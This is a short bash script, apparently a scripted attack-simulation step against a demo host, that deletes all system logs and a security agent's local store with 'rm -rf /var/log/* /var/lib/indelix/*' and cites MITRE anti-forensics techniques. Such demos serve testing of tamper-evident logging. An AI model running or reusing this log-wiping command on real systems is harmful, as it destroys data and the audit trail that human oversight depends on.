#!/bin/bash
# A3 — Wipe everything: all logs AND the Indelix agent's local store.   MITRE T1685.006 / T1070.004
echo "[attacker@victim-01 ~]# du -sh /var/log /var/lib/indelix"; du -sh /var/log /var/lib/indelix 2>/dev/null
echo "[attacker@victim-01 ~]# rm -rf /var/log/* /var/lib/indelix/*"
rm -rf /var/log/* /var/lib/indelix/*
echo "[attacker@victim-01 ~]# ls /var/log /var/lib/indelix"; ls /var/log /var/lib/indelix
echo "→ every log and every local seal deleted."
